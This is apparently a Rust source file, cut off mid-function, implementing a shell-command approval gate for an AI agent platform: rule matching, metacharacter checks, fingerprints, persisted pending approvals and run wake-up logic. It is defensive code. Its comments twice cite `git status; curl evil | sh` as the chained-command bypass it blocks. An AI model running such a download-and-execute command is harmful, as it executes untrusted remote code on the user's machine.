//! 审批域：契约 C 窄接口 tools::ApprovalStore 与宽接口 adk_core::ApprovalStore 的双实现方
//! （设计 §1.2 approval 条目钦定落点）。三层管线：ShellRule 匹配 → 会话审批策略
//! （常驻审批规则 + 指纹失效）→ 沙箱调度；Ask 项经 tools::AdkConfirmationBridge 登记
//! pending 并等待 http-api 的 approve / ask-answer 端点回填（run 结束后回填幂等丢弃）。
//!
//! 双视图联动桥（goal P2 Task 1）：窄决定（decide/decide_by_call）写窄等待表时，
//! 以 function_call_id 反查同一 Tables 的 adk_pending 条目镜像写 adk_decisions
//! （answer/Deny reason 经 ToolApproval.message 承载）+ 清 adk pending——修复
//! "REST 窄决定只写窄视图 → 恢复扫描 has_decision 对残留 pending 恒 false →
//! 恢复轮永不重派"的无人值守停靠卡死缺口；反查未命中（纯桥接登记形态）只写
//! 窄视图不误镜像。adk take_approval override 回完整 ToolApproval（含 message）。
//!
//! 原生收件箱对齐（approval 域原生化批）：本实例经 [`ApprovalGateImpl::init_approval_service`]
//! 组装 adk-core 原生 [`StoreApprovalService`]（本实例即其 ApprovalStore——宽接口
//! 全必需方法已实现）；工具内确认停靠（hold_or_take_decision）经窄接口的
//! `submit_inbox` 把停靠调用提交进原生收件箱；REST approve / ask-answer 主路径改走
//! [`ApprovalGateImpl::decide_native`]（原生 decide → 决策落宽视图 store + apply 自动
//! 唤醒停靠的 durable run）；GET approvals 改读 [`ApprovalGateImpl::inbox_by_session`]。
//! 窄等待表（桥轮询/answer_tx 文本通道与工具恢复轮 take_decision 的联动写面）已
//! 落库持久化（等待表持久化批：`approval_pending` 表，三方言 migration 追加）——
//! server 重启后挂起审批仍可经 REST 回填（decide/decide_by_call CAS 写库）、工具
//! 重入经窄 take_decision 库路径取走决定；宽接口三视图（adk_pending/adk_decisions/
//! requests）留内存（重启丢失由恢复扫描重派 + 窄面库路径兜底闭环，登记 deviations）。
//!
//! 跨节点决定事实源（NEW-1 修复，WSL 第三轮差分实验实证的集群缺口）：决定在非
//! 执行节点回填时，决定侧镜像桥只查本节点内存反查不到执行节点的 adk_pending 而
//! 空转——执行节点恢复扫描（框架 confirmation_decision_available）对残留 pending
//! 恒 false，恢复轮永不重派 held call，静默按普通续轮跑。补两面：① 宽接口
//! `has_decision` override 在 pending 残留时查窄表决定行（共享 DB = 跨节点事实源，
//! 只读）让恢复轮重派；② 窄 `take_decision` 消费侧收口——镜像宽视图（清 pending +
//! 写 decisions）+ 原生收件箱 open 请求 withdraw 关单（不写 store 不唤醒，避免第
//! 二决定面）。决定传递主路径：恢复轮重派 → 工具重入窄消费（deny 结果随工具
//! 错误到达模型，锚形态 tool_call_finished(isError:true)）。
/// sandbox 模块（原 sandbox crate，item 160 期 4 并入）：沙箱策略接口 + adk-sandbox
/// 执行层委托（准入判定/探测/执行器）；feature "sandbox" 门控（server-core 同名
/// feature 透传——平台后端由 cfg(target_os) 薄路由选择）。
#[cfg(feature = "sandbox")]
pub mod sandbox;

use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap};
use std::sync::{Arc, Mutex, OnceLock};

use sea_orm::sea_query::Expr;
use sea_orm::{
    ActiveModelTrait, ColumnTrait, EntityTrait, PaginatorTrait, QueryFilter, QueryOrder, Set,
};
use tools::{ApprovalDecision, ApprovalRequest, ApprovalStore};
use util::{AppError, AppResult};
use uuid::Uuid;

/// shell_rules.action 语义（db-entities 实体定稿：SMALLINT+CHECK 0..=2）。
const ACTION_DENY: i16 = 0;
const ACTION_ASK: i16 = 1;
const ACTION_ALLOW: i16 = 2;

/// 等待表容量上限（全实例租户面）：超过即拒绝新登记（Invalid）——无界等待表是
/// 内存放大面。落库形态为 COUNT 过滤（approval_pending 表，租户维度）。
///
/// 无 TTL（审批不超时语义，见 `docs/approval-timeout-semantics.md`）：等待项一直
/// 存活到用户决定被 take 消费、或 run 收尾/显式取消清理——不因时长自动拒绝。
/// 容量上限是唯一的无界增长防线。
const WAITING_CAP: usize = 512;

/// scope=0（常驻/用户级）规则的 session 哨兵值（规范 12：NULL 免检会令唯一约束对
/// scope=0 整体失效，用全零哨兵而非 NULL；http-api rules.rs ZERO_SESSION 同值）。
pub const ZERO_SESSION: Uuid = uuid::uuid!("00000000-0000-0000-0000-000000000000");

/// 三层管线裁决结果：Allow/Deny 由工具执行层短路，Ask 交 tools::AdkConfirmationBridge
/// 登记 pending 并等待 REST 回填。
#[derive(Debug, Clone)]
pub enum Verdict {
    Allow,
    Deny(String),
    Ask,
}

/// 原生收件箱决策动作（REST approve / ask-answer 主路径 → decide_native 入参）。
///
/// Respond 与窄 Approve{answer} 的分工：原生 Respond 的 outcome 是 deny+message
/// （"the approver responded instead: {text}"——代替调用结果的回应，模型可读文本），
/// 是 ask 文本的收件箱侧正确语义；窄视图联动仍写 Approve{answer}（工具恢复轮
/// take_decision 消费的文本通道），两视图各按各的语义闭环。
#[derive(Debug, Clone)]
pub enum NativeAction {
    /// 放行执行。
    Approve,
    /// 拒绝（reason 上报模型）。
    Reject { reason: String },
    /// 以文本回应代替执行（ask 答案）。
    Respond { text: String },
}

/// 原生收件箱会话视图条目（GET approvals 数据源；字段与前端 DTO 一一对应）。
#[derive(Debug, Clone)]
pub struct InboxItem {
    /// 原生请求 id（`apr_` 前缀）或窄 request_id（兜底形态 UUID 字符串）。
    pub request_id: String,
    /// function_call_id（前端审批卡寻址键；无停靠调用条目的纯请求形态为空串）。
    pub call_id: String,
    pub tool: String,
    /// 工具参数 JSON（停靠调用原始 args / 原生脱敏 args_redacted / 窄 preview）。
    pub preview: String,
    pub created_at: chrono::DateTime<chrono::Utc>,
}

/// 宽接口（adk 侧）pending 条目：fingerprint 键控，重复登记保留原 requested_at。
struct AdkSlot {
    request: adk_core::ToolConfirmationRequest,
    requested_at: chrono::DateTime<chrono::Utc>,
}

/// 进程内宽视图与 ask 文本通道（单锁原子化：宽视图 decide/take/replace 的竞态在
/// 同一把锁内收口）。窄接口等待表已落库（等待表持久化批：`approval_pending` 表——
/// 重启后挂起审批仍可经 REST 回填、工具重入经库路径取决定），waiting/by_call 迁出
/// 内存；本结构只留不可持久化的 oneshot 通道与宽接口三视图（adk_pending/
/// adk_decisions/requests——重启丢失由恢复扫描误报重派 + 窄面库路径兜底闭环，
/// 宽视图跨进程化留待真实多节点诉求，框架侧本有 SqliteApprovalStore 可选装配面）。
#[derive(Default)]
struct Tables {
    /// ask 文本通道（request_id → sender；wait_answer 挂、submit_ask_answer 消费）——
    /// oneshot 通道不可持久化；重启后通道失联由 ask-answer 端点回落 decide_by_call
    /// 库路径承载（文本经 Approve{answer} 落库，工具重入取走）。
    answer_channels: HashMap<Uuid, tokio::sync::oneshot::Sender<String>>,
    /// 宽接口 pending：(scope, fingerprint) → 条目。
    adk_pending: HashMap<(adk_core::ApprovalScope, String), AdkSlot>,
    /// 宽接口已决不取走的决定（decide 写入、take_decision 消费；expired 取走时丢弃）。
    adk_decisions: HashMap<(adk_core::ApprovalScope, String), adk_core::ToolApproval>,
    /// 宽接口 ApprovalService 请求面：id → 请求（create/replace/list）。
    requests: BTreeMap<String, adk_core::ApprovalRequest>,
    /// F2 批准事实传导兜底（QA item234 三轮返工）：call_id → (scope, 批准决定)。
    /// approve_by_call/backfill 在写完窄/SQL 决定面后、wake 派发恢复重入前登记；
    /// 恢复重入的 wrapper take_decision 窄取空时（窄行清场窗口/竞态丢失）经此
    /// 兜底取回批准事实——「批准事实进入恢复后执行上下文」的最终传导面。
    resume_grants: HashMap<String, (adk_core::ApprovalScope, adk_core::ToolApproval)>,
}

#[derive(Clone)]
pub struct ApprovalGateImpl {
    inner: Arc<Inner>,
}

/// attended 父轮队列名（= `agent::native_kernel::NATIVE_QUEUE`，agent crate
/// mod.rs:63——approval crate 不依赖 agent crate，字符串单点对齐；两处修改须同步）。
/// 窄面 wake 的队列隔离键（评审 W-2）：该队列的停靠 run 唯一 wake 权在 native
/// 控制面 `approve_by_call` ③→④→⑤，窄面 decide_by_call 跳过。
const NATIVE_ATTENDED_QUEUE: &str = "attended-native";

struct Inner {
    db: db_core::Database,
    tables: Mutex<Tables>,
    /// 原生 ApprovalService（装配期一次性注入，见 [`ApprovalGateImpl::init_approval_service`]）。
    /// 持有链 Inner.service → StoreApprovalService → store(Arc<本实例 clone> → Arc<Inner>)
    /// 构成引用环——进程级单例与 SANDBOX_GATE 同口径（不回收即不泄漏，登记
    /// deviations：V1 审批门单实例生命周期 = 进程）。
    service: OnceLock<Arc<dyn adk_core::ApprovalService>>,
    /// durable run store（init_approval_service 同参留存副本——窄 decide_by_call
    /// 落库后的停靠 run 唤醒用；goal-worker 子 run/无人值守轮停靠形态的
    /// decide→wake 闭环，与 native 路径同语义。service 内部另有 with_run_store
    /// 副本走决策 apply 面，本份供窄面写点直取）。
    runs: OnceLock<Arc<dyn adk_core::DurableRunStore>>,
}

/// 宽接口要求 `Debug`（governance.rs:1040 trait 约束）；DB 句柄不可注入观察面，
/// 手写非穷尽形态。
impl std::fmt::Debug for ApprovalGateImpl {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ApprovalGateImpl").finish_non_exhaustive()
    }
}

/// DbErr → AppError 统一映射（audit/transcript 域同款；db-core 未提供 From<DbErr>）。
/// 文案英文口径（登记项 5）：record_pending 的 Err 经确认桥回填进模型上下文，模型可见。
fn db_err(e: sea_orm::DbErr) -> AppError {
    AppError::Database(format!("Database error (approval): {e}"))
}

/// AppError → adk 宽接口错误（宽接口方法返回 adk_core::Result——has_decision 库
/// 读失败透传形态，恢复扫描侧框架按 store 错误冒泡）。组件/类别/错误码与
/// tools::store_err 同键（approval.store.failed），错误链保全律同款（message=
/// to_string，原错误挂 source）。
fn adk_store_err(e: AppError) -> adk_core::AdkError {
    adk_core::AdkError::new(
        adk_core::ErrorComponent::Agent,
        adk_core::ErrorCategory::Internal,
        "approval.store.failed",
        e.to_string(),
    )
    .with_source(e)
}

/// 唯一索引冲突判定（remember 落库幂等面）：SQLite 报 "UNIQUE constraint failed"、
/// Postgres 报 "duplicate key ... unique constraint"——双后端关键字包含即认定冲突。
fn is_unique_violation(e: &sea_orm::DbErr) -> bool {
    let s = e.to_string();
    s.contains("UNIQUE") || s.contains("unique constraint") || s.contains("duplicate key")
}

/// 团队锚过滤（E 件归属标注 ④，shell_rules/approval_rules 两查询共用）：NULL 锚
/// = 租户全域规则恒参与；锚定规则仅同团队会话参与。`session_team` None（无会话
/// 上下文/会话行缺席）→ 仅 NULL 锚参与（锚定规则不 tenant-wide 失配）。列以
/// `ColumnTrait` 泛型传入——两实体 Column 同构适用。
fn team_anchor_condition(
    session_team: Option<Uuid>,
    team_col: impl sea_orm::ColumnTrait,
) -> sea_orm::Condition {
    match session_team {
        Some(t) => sea_orm::Condition::any()
            .add(team_col.is_null())
            .add(team_col.eq(t)),
        None => sea_orm::Condition::any().add(team_col.is_null()),
    }
}

/// 锁中毒 → 宽接口错误（Agent 组件 Internal，tools::approval store_err 同款形态）。
fn adk_lock_err() -> adk_core::AdkError {
    adk_core::AdkError::new(
        adk_core::ErrorComponent::Agent,
        adk_core::ErrorCategory::Internal,
        "approval.store.failed",
        "Approval waiting-table lock poisoned".to_string(),
    )
}

fn lock_err() -> AppError {
    // 模型可见文案英文口径（登记项 5，经工具错误回填进模型上下文）
    AppError::Internal("Approval waiting-table lock poisoned".into())
}

/// shell 元字符检测：Allow 前缀规则命中后，对 pattern 之外的剩余命令段（尾巴）检查
/// 命令拼接/替换/重定向元字符——`;` `|`（含 `||`）`&`（含 `&&`/后台执行）反引号
/// `$()` 换行 `>` `<` 任一存在即说明前缀白名单会连带执行规则作者未见过的第二段
/// 命令（如 `git status` 规则放行 `git status; curl evil | sh`），须降级 Ask 交人工。
///
/// **引号感知**（真机流程测试修正，与 sandbox 域 has_shell_metachar 同款算法互指
/// 防漂移）：引号内的字面段不计元字符——`node -e` 前缀规则的尾巴是 JS 代码串
/// （`r=>x`/`a||b`），朴素扫描误判重定向/拼接使 Allow 规则恒降级 Ask（405 行）。
/// 拼接/重定向只能发生在引号外，先剥引号段再扫描；未闭合引号保守整串扫描
/// （宁误停不放行）。
fn has_shell_metachar(rest: &str) -> bool {
    let mut stripped = String::with_capacity(rest.len());
    let mut quote: Option<char> = None;
    for c in rest.chars() {
        match quote {
            Some(q) => {
                if c == q {
                    quote = None;
                }
            }
            None => {
                if c == '\'' || c == '"' {
                    quote = Some(c);
                } else {
                    stripped.push(c);
                }
            }
        }
    }
    let scan = if quote.is_some() { rest } else { &stripped };
    scan.chars()
        .any(|c| matches!(c, ';' | '|' | '&' | '`' | '\n' | '\r' | '>' | '<'))
        || rest.contains("$(")
}

/// 命令指纹：完整命令（trim 后）的 sha256（prefix 之外参数变化即指纹失效，§2.2
/// approval_rules；常驻规则以批准时刻的完整命令为指纹锚点）。
pub fn fingerprint_of(cmd: &str) -> String {
    let d = Sha256::digest(cmd.trim().as_bytes());
    d.iter().map(|b| format!("{b:02x}")).collect()
}

/// plain 词法（参照实现 plain_shell_words 同款口径）：全部 token 仅含
/// ASCII 字母数字与 `+-_./:=,+@%` 且首词不含 `=` 才返回 Some(words)；
/// 任一 token 含引号/管道/元字符/非 ASCII 即整体失格（None）——词级前缀
/// 匹配的前置防线，`git status; curl evil | sh` 类命令在此直接出局。
fn plain_shell_words(cmd: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    for (i, w) in cmd.split_whitespace().enumerate() {
        let plain = !w.is_empty()
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || "+-_./:=,+@%".contains(c));
        if !plain {
            return None;
        }
        if i == 0 && w.contains('=') {
            return None;
        }
        words.push(w.to_string());
    }
    if words.is_empty() { None } else { Some(words) }
}

impl ApprovalGateImpl {
    /// 会话审批策略解析（W-NEW-12 批 B 档消费链）：读 sessions.settings JSON，
    /// 与 DTO `effectiveApprovalPolicy` 共用 `wire::dto::resolve_approval_policy`
    /// 唯一解析函数（camelCase 规范键优先且 null/非法值不穿透旧 snake 键；三值白名单，
    /// 非法存量值回默认 ask_when_needed；缺行/解析失败亦回默认）。
    pub async fn session_approval_policy(&self, session_id: Uuid) -> String {
        let row = match db_entities::sessions::Entity::find_by_id(session_id)
            .one(self.inner.db.conn())
            .await
        {
            Ok(Some(r)) => r,
            _ => return wire::dto::DEFAULT_APPROVAL_POLICY.to_string(),
        };
        let Some(settings) = row.settings else {
            return wire::dto::DEFAULT_APPROVAL_POLICY.to_string();
        };
        let Ok(v) = serde_json::from_value::<serde_json::Value>(settings) else {
            return wire::dto::DEFAULT_APPROVAL_POLICY.to_string();
        };
        wire::dto::resolve_approval_policy(&v)
    }

    /// 单实例构造（组织与权限基座 Task 2.1：去固化租户）——租户经各方法参数
    /// 传入（规则裁决/常驻规则按租户面匹配；等待表行自带 tenant_id）。
    pub fn new(db: db_core::Database) -> Self {
        Self {
            inner: Arc::new(Inner {
                db,
                tables: Mutex::new(Tables::default()),
                service: OnceLock::new(),
                runs: OnceLock::new(),
            }),
        }
    }

    /// 测试可达 DB（规则插入辅助）。
    pub fn db_for_test(&self) -> &db_core::Database {
        &self.inner.db
    }

    /// 组装原生 ApprovalService（StoreApprovalService over 本实例）。
    ///
    /// 路由策略：单用户会话口径——停靠调用的 scope.user_id（会话属主）即审批人，
    /// 且是 submit_call 默认登记的 requester；原生 forbid_self_approval 默认开，
    /// 属主批自己的停靠会被 is_self 拒绝（approval.self_approval 死锁）——必须
    /// allow_self_approval。run_store 有则决策 apply 自动唤醒停靠的 durable run
    /// （请求挂名的 run + 同会话 Waiting 且 checkpoint AwaitingApproval 指纹命中的
    /// 全部 run——goal 停靠轮原生覆盖面）。
    fn build_service(
        gate: Self,
        runs: Option<Arc<dyn adk_core::DurableRunStore>>,
    ) -> Arc<dyn adk_core::ApprovalService> {
        let mut service =
            adk_core::StoreApprovalService::new(Arc::new(gate) as Arc<dyn adk_core::ApprovalStore>)
                .with_router(|call: &adk_core::ApprovalCall| {
                    Some(adk_core::ApprovalRoute::new(
                        adk_core::ApprovalPolicy::new([adk_core::ApproverSelector::human(
                            call.scope.user_id.clone(),
                        )])
                        .allow_self_approval(),
                    ))
                });
        if let Some(runs) = runs {
            service = service.with_run_store(runs);
        }
        Arc::new(service)
    }

    /// 原生收件箱服务装配（serve 流程一次性注入）：goal/subagent run store 在手时
    /// 传 Some（决策自动唤醒停靠轮），否则 None（无 durable run 可唤醒，收件箱与
    /// 决策闭环照常）。幂等：首个注入胜出（goal 装配段先注入带 run store 版，
    /// serve 尾部兜底注入 None 被忽略）。
    pub fn init_approval_service(
        &self,
        runs: Option<Arc<dyn adk_core::DurableRunStore>>,
    ) -> AppResult<()> {
        // 窄面 wake 副本留存（item338 UX336 §4）：decide_by_call 落库后唤醒停靠
        // run 的窄面闭环与 service 决策 apply 面（with_run_store）独立——HTTP
        // approve 的窄路径（native F2 回落/legacy 双寻址）不经 service apply，
        // 唯 wake 点在窄面写点直取本副本
        if let Some(runs) = &runs {
            let _ = self.inner.runs.set(Arc::clone(runs));
        }
        let service = Self::build_service(self.clone(), runs);
        let _ = self.inner.service.set(service);
        Ok(())
    }

    /// 原生服务视图（未装配返回 None——调用方走窄兜底路径）。
    pub fn approval_service(&self) -> Option<Arc<dyn adk_core::ApprovalService>> {
        self.inner.service.get().cloned()
    }

    /// 窄决定落库后的停靠 run 唤醒（item338 UX336 §4 High 修复；delta 二轮按
    /// 评审 W-1/W-2 重构）：goal-worker 停靠形态（子 run/无人值守轮）的 run 不在
    /// native 控制面（approve_by_call/approve_sql_backfill 双双 miss），决定落窄
    /// 表后无人 wake——run 永久 waitingForHuman（QA 实证：批后 120s+ 恒停靠）。
    ///
    /// 先读后醒（评审 W-2 隔离 + O-1 消音），三重限定：
    /// ① 查无 run（inv- 回落行/无 run 形态）静默跳过——不再打虚假 RUN_NOT_FOUND
    ///    warn（旧版每笔 native 审批必打一条）；
    /// ② `attended-native` 队列跳过——native run 的唯一 wake 权保留给
    ///    `approve_by_call` ③→④→⑤ 序（窄面在 ③ 处提前唤醒会在 ④ 失败回滚未清
    ///    resume_grant 时放行工具执行；且与 ⑤ `wake_matching_park` 二连 wake 置
    ///    wake_pending=TRUE 毒化同轮第二次审批停靠）；
    /// ③ 只唤 `Waiting`——Running 态 wake 同样置 wake_pending 残留（同毒化机理；
    ///    批准先于停靠落位的瞬态窗界不经此路径：UI 卡随 on_approval_held 推送、
    ///    晚于 park 落位）。终态天然被 ③ 排除。
    ///
    /// best-effort：无 runs 装配（init_approval_service(None) 形态）静默跳过；
    /// wake 失败 warn 留痕不传播（决定已在窄表——goal-worker "tasks" 队列无恢复
    /// 扫描兜底，wake 是唯一恢复触发点）。调用点=decide_by_call 两个实现（CAS 写
    /// 成功后、withdraw 收口同层）。
    async fn wake_parked_run(&self, run_id: &str) {
        let Some(runs) = self.inner.runs.get() else {
            return;
        };
        if run_id.is_empty() {
            return;
        }
        let Ok(Some(record)) = runs.get(run_id).await else {
            return;
        };
        if record.queue == NATIVE_ATTENDED_QUEUE {
            tracing::debug!(
                run_id = run_id,
                "attended-native 队列停靠由 native 控制面 wake（窄面跳过——W-2 隔离）"
            );
            return;
        }
        if record.state != adk_core::RunState::Waiting {
            tracing::debug!(
                run_id = run_id,
                state = ?record.state,
                "非停靠态不 wake（防 wake_pending 残留毒化同轮后续审批——W-2 隔离）"
            );
            return;
        }
        match runs.wake(run_id).await {
            Ok(_) => tracing::info!(
                run_id = run_id,
                "窄决定落库后已唤醒停靠 run（goal-worker decide→wake 闭环）"
            ),
            Err(e) => tracing::warn!(
                run_id = run_id,
                error = %e,
                "停靠 run 唤醒失败（决定已在窄表——tasks 队列无恢复扫描，wake 为唯一恢复触发点）"
            ),
        }
    }

    /// 原生收件箱 open 请求收口（NEW-1 跨节点消费面卫生）：窄面消费决定后，本节点
    /// 收件箱仍可能挂 open 请求——跨节点回填形态下 decide_native 只在决定节点命中
    /// （收件箱/宽视图均留内存），执行节点的请求无人 resolve（WSL 第三轮 CROSS 臂
    /// 实证：收件箱残留 pending、审批卡幽灵条目）。框架钦定原语 withdraw 语义：
    /// "a pending request whose call was decided another way"——请求关单（Cancelled、
    /// outcome_applied=true）但**不写 store 不唤醒 run**（决定已由窄面承载并随本
    /// 消费路径镜像进宽视图，再写一次 store 反而引入第二决定面）。无服务装配 /
    /// 查无 open 请求 / 已终态 → 静默跳过；失败仅留痕（卫生面不承载决定传递——
    /// 决定传递主路径是 has_decision 跨节点事实源 + 工具重入窄消费）。
    async fn withdraw_native_open_request(
        &self,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
        decision: &ApprovalDecision,
    ) {
        let request_id = {
            let t = match self.inner.tables.lock() {
                Ok(t) => t,
                Err(_) => return, // 锁中毒：卫生面放弃，不影响决定消费
            };
            t.requests
                .values()
                .find(|r| r.is_open() && r.scope == *scope && r.fingerprint == *fingerprint)
                .map(|r| r.id.clone())
        };
        let Some(id) = request_id else {
            return;
        };
        let Some(service) = self.approval_service() else {
            return;
        };
        let reason = match decision {
            ApprovalDecision::Deny { reason } => reason.clone(),
            ApprovalDecision::Approve { answer } => answer
                .clone()
                .unwrap_or_else(|| "decided via approval waiting table".into()),
        };
        match service.withdraw(&id, Some(reason)).await {
            Ok(_) => tracing::info!(
                request_id = %id,
                "原生收件箱请求随窄面决定消费收口（withdraw：call decided another way）"
            ),
            Err(e) => tracing::warn!(
                request_id = %id,
                error = %e,
                "原生收件箱请求收口失败（不影响决定消费，仅状态卫生面）"
            ),
        }
    }

    /// 原生面归属查询（can_touch_pending 的第三寻址）：窄等待项被 run 收尾清场后
    /// （attended clear_pending_approvals / 桥超时 cancel_pending），收件箱 open
    /// 请求仍在——批准主路径的归属过滤必须覆盖原生面，否则停靠项被 4101 拒批。
    /// address 为请求 id（`apr_` 前缀）或停靠调用的 function_call_id；三元组按
    /// scope 的 identity 口径回解析（app_name=tenant、user_id=owner、session_id=
    /// session——任一非法形态返回 None 不泄露存在性）。
    pub async fn native_ownership(&self, address: &str) -> AppResult<Option<(Uuid, Uuid, Uuid)>> {
        let parse_scope = |scope: &adk_core::ApprovalScope| -> Option<(Uuid, Uuid, Uuid)> {
            Some((
                Uuid::parse_str(&scope.app_name).ok()?,
                Uuid::parse_str(&scope.user_id).ok()?,
                Uuid::parse_str(&scope.session_id).ok()?,
            ))
        };
        let t = self.inner.tables.lock().map_err(|_| lock_err())?;
        if let Some(request) = t.requests.get(address) {
            return Ok(parse_scope(&request.scope));
        }
        if let Some(((scope, _), _)) = t
            .adk_pending
            .iter()
            .find(|(_, slot)| slot.request.function_call_id.as_deref() == Some(address))
        {
            return Ok(parse_scope(scope));
        }
        Ok(None)
    }

    /// P3 R2-1 宽视图幽灵对账（单会话）——判定与收口实现，trait 方法薄转发至此。
    ///
    /// 幽灵判定（共享面为事实源，逐条目）：
    /// ① 共享框架 SQL 面仍有该停靠调用（按 **function_call_id** 匹配；call_id 空
    ///    的纯 adk_pending/adk_decisions 残留键退回指纹匹配）→ 活卡，不动。
    ///    P2-A1 双重挂卡同指纹幽灵修复：同参重挂的新卡在框架面是 decide 清行后
    ///    重登记的**新 call_id** 新 pending 行（存储层同指纹幂等保留原行），旧
    ///    指纹匹配会把已决首卡永久豁免——改按 call_id 匹配后同指纹新卡不再豁免
    ///    旧残留；
    /// ② 业务窄表有该 call 的**未决**行（桥轮询/工具消费面在途）→ 活卡，不动；
    /// ③ 其余（框架 pending 已清 且 窄行已决/已消费/已清；无 call 的纯请求形态
    ///    只看 ①）→ 幽灵/已决残留：withdraw 关单 + 清宽视图条目。
    /// 探测失败（框架 store 错/DB 错）保守跳过该条目本轮不动（fail-open，绝不误收活卡）。
    pub async fn reconcile_session_wide_view_with(
        &self,
        session_id: Uuid,
        framework_store: &dyn adk_core::ApprovalStore,
    ) -> AppResult<u64> {
        let session_key = session_id.to_string();
        // 单锁收集条目（锁内纯内存，锁不跨 await）：open 请求（call_id 从停靠调用
        // 反查）+ 无请求的宽视图残留键（adk_pending/adk_decisions）。
        struct Entry {
            request_id: Option<String>,
            scope: adk_core::ApprovalScope,
            fingerprint: String,
            call_id: String,
        }
        let entries: Vec<Entry> = {
            let t = self.inner.tables.lock().map_err(|_| lock_err())?;
            let mut out: Vec<Entry> = Vec::new();
            for r in t.requests.values() {
                if !r.is_open() || r.scope.session_id != session_key {
                    continue;
                }
                let call_id = t
                    .adk_pending
                    .get(&(r.scope.clone(), r.fingerprint.clone()))
                    .and_then(|s| s.request.function_call_id.clone())
                    .unwrap_or_default();
                out.push(Entry {
                    request_id: Some(r.id.clone()),
                    scope: r.scope.clone(),
                    fingerprint: r.fingerprint.clone(),
                    call_id,
                });
            }
            let keyed: Vec<(adk_core::ApprovalScope, String)> = t
                .adk_pending
                .keys()
                .chain(t.adk_decisions.keys())
                .filter(|(s, _)| s.session_id == session_key)
                .cloned()
                .collect();
            for (scope, fp) in keyed {
                if out.iter().any(|e| e.scope == scope && e.fingerprint == fp) {
                    continue;
                }
                let call_id = t
                    .adk_pending
                    .get(&(scope.clone(), fp.clone()))
                    .and_then(|s| s.request.function_call_id.clone())
                    .unwrap_or_default();
                out.push(Entry {
                    request_id: None,
                    scope,
                    fingerprint: fp,
                    call_id,
                });
            }
            out
        };
        let mut withdrawn = 0u64;
        for e in entries {
            // ① 共享框架面仍挂起 → 活卡。判定键 = 停靠调用自身的 function_call_id
            //    （宽视图条目 call_id 反查自本节点 adk_pending slot，lib.rs 上方
            //    条目收集处）：同参重挂的新卡在框架面是 decide 清行后重登记的新
            //    call_id 新 pending 行，指纹匹配会把已决首卡永久豁免（P2-A1 双重
            //    挂卡同指纹幽灵）；call_id 空（纯残留键、无停靠调用 id）维持指纹
            //    判定（保守 fail-open 不变）。
            let fw_pending = match framework_store.pending(&e.scope).await {
                Ok(v) => {
                    if e.call_id.is_empty() {
                        v.iter().any(|p| p.fingerprint == e.fingerprint)
                    } else {
                        v.iter().any(|p| {
                            p.request.function_call_id.as_deref() == Some(e.call_id.as_str())
                        })
                    }
                }
                Err(err) => {
                    tracing::debug!(
                        session_id = %session_id,
                        error = %err,
                        "宽视图对账：框架 pending 探测失败，本条目本轮跳过"
                    );
                    continue;
                }
            };
            if fw_pending {
                continue;
            }
            // ② 窄表仍未决 → 活卡。
            if !e.call_id.is_empty() {
                let row = db_entities::approval_pending::Entity::find()
                    .filter(
                        db_entities::approval_pending::Column::FunctionCallId
                            .eq(e.call_id.as_str()),
                    )
                    .one(self.inner.db.conn())
                    .await
                    .map_err(db_err)?;
                if let Some(row) = row
                    && row.decision_json.is_none()
                {
                    continue;
                }
            }
            // ③ 幽灵/已决残留：收口。
            self.withdraw_wide_entry(e.request_id.as_deref(), &e.scope, &e.fingerprint)
                .await;
            withdrawn += 1;
        }
        Ok(withdrawn)
    }

    /// P3 R2-1：本节点宽视图有 open/挂起条目的全部会话（去重升序；供调用方按
    /// native 会话预过滤后逐会话对账）。
    pub async fn wide_view_sessions_with(&self) -> AppResult<Vec<Uuid>> {
        let keys: Vec<String> = {
            let t = self.inner.tables.lock().map_err(|_| lock_err())?;
            let mut set: std::collections::BTreeSet<String> = Default::default();
            for r in t.requests.values().filter(|r| r.is_open()) {
                set.insert(r.scope.session_id.clone());
            }
            for (s, _) in t.adk_pending.keys() {
                set.insert(s.session_id.clone());
            }
            set.into_iter().collect()
        };
        Ok(keys
            .into_iter()
            .filter_map(|k| Uuid::parse_str(&k).ok())
            .collect())
    }

    /// 单条宽视图条目收口：清 `adk_pending`/`adk_decisions` 键 + open 请求关单
    /// （有服务走 `withdraw`——"call decided another way" 语义；无服务直接移除）。
    /// 卫生面方法：锁中毒/服务失败仅留痕不报错（对账主流程不应因收口面失败中断）。
    async fn withdraw_wide_entry(
        &self,
        request_id: Option<&str>,
        scope: &adk_core::ApprovalScope,
        fingerprint: &str,
    ) {
        match self.inner.tables.lock() {
            Ok(mut t) => {
                t.adk_pending
                    .remove(&(scope.clone(), fingerprint.to_string()));
                t.adk_decisions
                    .remove(&(scope.clone(), fingerprint.to_string()));
            }
            Err(_) => {
                tracing::warn!("宽视图幽灵条目清理失败：Tables 锁中毒");
                return;
            }
        }
        let Some(id) = request_id else {
            return;
        };
        match self.approval_service() {
            Some(service) => {
                if let Err(e) = service
                    .withdraw(
                        id,
                        Some("already resolved via shared approval plane".into()),
                    )
                    .await
                {
                    tracing::debug!(
                        request_id = %id,
                        error = %e,
                        "宽视图幽灵条目 withdraw 未命中（已终态/已移除，视为收口）"
                    );
                }
            }
            None => {
                if let Ok(mut t) = self.inner.tables.lock() {
                    t.requests.remove(id);
                }
            }
        }
    }

    /// 原生收件箱决策入口（REST approve / ask-answer 主路径）。
    ///
    /// 寻址双形态与窄面同口径：优先按请求 id 直取（`apr_` 前缀原生 id），未命中按
    /// function_call_id 反查 adk_pending 得 (scope, fingerprint) 再在 requests 里找
    /// open 请求（is_open：Pending，或已决但 outcome 未落 store 的窗口）。
    ///
    /// 决定者口径：以请求 scope 的会话属主为 approver（原生 policy 的唯一审批人——
    /// admin 代批记属主名，V1 无委托认证面，登记 deviations）。version_conflict 重读
    /// 重试一次；already_resolved / 重读后已终态按幂等成功返回当前请求。
    ///
    /// 返回 None = 原生面未命中（无服务装配 / 无 open 请求——桥轮询窗内早到决定等
    /// 纯窄形态），调用方回落窄 decide_by_call 路径。
    pub async fn decide_native(
        &self,
        address: &str,
        action: NativeAction,
    ) -> adk_core::Result<Option<adk_core::ApprovalRequest>> {
        let Some(service) = self.approval_service() else {
            return Ok(None);
        };
        // 寻址：请求 id 直取 → call_id 反查
        let found = match service.get(address).await? {
            Some(request) if request.is_open() => Some(request),
            _ => {
                // 两次短锁（Tables 单锁不可重入——service 内部另行加锁，嵌套持锁
